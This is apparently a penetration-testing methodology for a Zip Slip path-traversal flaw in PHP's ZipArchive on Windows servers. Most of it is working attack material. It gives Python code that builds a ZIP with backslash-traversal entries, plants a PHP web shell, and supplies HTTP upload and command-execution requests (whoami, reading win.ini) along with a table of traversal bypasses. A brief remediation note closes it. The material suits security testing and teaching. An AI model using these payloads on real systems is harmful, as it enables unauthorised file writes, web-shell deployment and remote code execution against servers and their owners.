# PHP ZipArchive Zip Slip via Windows Backslash Path Traversal

## Overview

PHP applications extracting user-supplied ZIP archives using `ZipArchive::extractTo()` on Windows are vulnerable to path traversal when filename validation uses Unix-only regex patterns. If validator checks for forward-slash traversal (`/..`) but not backslash (`\..`), attacker crafts ZIP with Windows-style traversal entry that bypasses check entirely → arbitrary file write outside extraction directory → web shell deployment or configuration overwrite → RCE.

## Indicators of Vulnerability

- App accepts ZIP, `.h5p`, or other archive uploads and extracts server-side
- Hosted on Windows server (IIS, Apache on Windows, any Windows PHP runtime)
- Path validation uses regex checking only `/` as separator, e.g. `/(^[\._]|\/[\._])/`
- PHP `ZipArchive::extractTo()` used w/o post-extraction path canonicalization
- Extracted to web-accessible directory (e.g. `sites/default/files/`, `uploads/`, `webroot/`)

## Exploitation Methodology

1. Confirm app extracts archives server-side. Upload benign ZIP, verify extracted file accessible via HTTP.

2. Identify extraction root. Note where extracted files land.

3. Craft malicious ZIP w/ backslash-traversal entry name:

```python
import zipfile

with zipfile.ZipFile('traversal.zip', 'w') as zf:
    zf.writestr(
        '..\\..\\webroot\\shell.php',      # backslash traversal — bypasses Unix-only regex
        '<?php system($_GET["cmd"]); ?>'   # web shell payload
    )
```

For H5P or other format-specific containers, rename `.zip` to expected extension (`.h5p`, `.nupkg`, etc.).

4. Upload crafted archive via normal file upload interface.

5. Observe extraction behavior. Validator checks:
```php
// Known-bad: only checks Unix separator /
// Backslash traversal ..\..\ contains no / → regex doesn't match → not skipped
if (preg_match('/(^[\._]|\/[\._])/', $fileName) !== 0) {
    continue;
}
```

6. PHP extracts entry. On Windows, `ZipArchive::extractTo()` resolves `\` as path separator:
```php
// ..\..\webroot\shell.php resolves relative to extraction root,
// walks up two levels, writes into webroot
$zip->extractTo($extractionDir, $fileName);
```

7. Verify file written to traversal destination via HTTP request.

## Example Requests and Responses

**Upload request:**
```http
POST /api/v1/content/upload HTTP/1.1
Host: target.example.com
Content-Type: multipart/form-data; boundary=----Boundary
Cookie: session=<token>

------Boundary
Content-Disposition: form-data; name="file"; filename="traversal.h5p"
Content-Type: application/zip

<binary ZIP w/ entry name: ..\..\webroot\shell.php>
------Boundary--
```

**Server response:**
```http
HTTP/1.1 200 OK
{"status":"ok","message":"Package uploaded successfully"}
```

**Confirmation:**
```http
GET /shell.php?cmd=whoami HTTP/1.1

HTTP/1.1 200 OK
nt authority\iis apppool\defaultapppool
```

## Validation and Impact Demonstration

### CONFIRM — Canary file

```python
import zipfile
with zipfile.ZipFile('canary.zip', 'w') as zf:
    zf.writestr('..\\..\\webroot\\traversal-test.txt', 'zip-slip-canary')
```

```http
GET /traversal-test.txt HTTP/1.1
# 200 OK with body "zip-slip-canary" confirms arbitrary file write
```

### EXPLOIT — Write web shell

```python
import zipfile
with zipfile.ZipFile('exploit.zip', 'w') as zf:
    zf.writestr('..\\..\\webroot\\shell.php', '<?php system($_GET["cmd"]); ?>')
```

### POC — Demonstrate RCE

```http
GET /shell.php?cmd=whoami HTTP/1.1
# Server process username in response confirms OS command execution

GET /shell.php?cmd=type+C%3A%5CWindows%5Cwin.ini HTTP/1.1
```

## Key Takeaways

- Regex validators checking only `/` bypassed on Windows because PHP's `ZipArchive::extractTo()` also resolves `\`. Pattern `/(^[\._]|\/[\._])/` is concrete example of this incomplete validation.
- Where to look: PHP on Windows accepting archive uploads (ZIP, `.h5p`, `.nupkg`, `.jar`) and extracting w/ `ZipArchive::extractTo()` w/o post-extraction `realpath()` verification.

**Windows-specific bypass table:**

| Bypass | Description |
|--------|-------------|
| `..\..\file` | Backslash traversal (Windows path separator) |
| `\\.\\path` | Double-backslash UNC-style prefix |
| `C:\absolute\path` | Absolute Windows path (PHP version dependent) |

- **Severity**: P1 — arbitrary file write to web-accessible directory w/ direct path to RCE via web shell; also enables config overwrite (`.htaccess`, `settings.php`).
- **Correct remediation**: Normalize entry names by replacing `\` w/ `/` before any regex validation; resolve full extraction path with `realpath()` after joining w/ extraction root and assert strictly prefixed by root.
